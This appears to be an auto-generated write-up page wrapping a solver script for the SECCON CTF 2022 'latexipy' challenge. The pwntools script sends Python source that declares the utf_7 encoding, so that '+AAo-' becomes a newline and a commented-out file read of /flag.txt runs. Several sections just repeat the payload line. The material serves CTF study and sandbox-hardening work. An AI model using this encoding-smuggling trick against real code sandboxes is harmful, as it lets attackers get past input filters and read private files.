# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-351199DF3908C193`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202211_SECCON_CTF_2022_Quals/misc/latexipy/solver/solver.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202211_SECCON_CTF_2022_Quals/misc/latexipy/solver/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

-*- coding: utf_7 -*- #+AAo-print(open("/flag.txt").read())

## Concept

-*- coding: utf_7 -*- #+AAo-print(open("/flag.txt").read())

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

-*- coding: utf_7 -*- #+AAo-print(open("/flag.txt").read())

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import os
import pwn

io = pwn.remote(os.getenv("SECCON_HOST"), os.getenv("SECCON_PORT"))

assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()

payload += "__EOF__"

io.sendlineafter(b"__EOF__):", payload.encode())

print(io.recvall().decode())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202211_SECCON_CTF_2022_Quals/misc/latexipy/solver/solver.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202211_SECCON_CTF_2022_Quals/misc/latexipy/solver/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
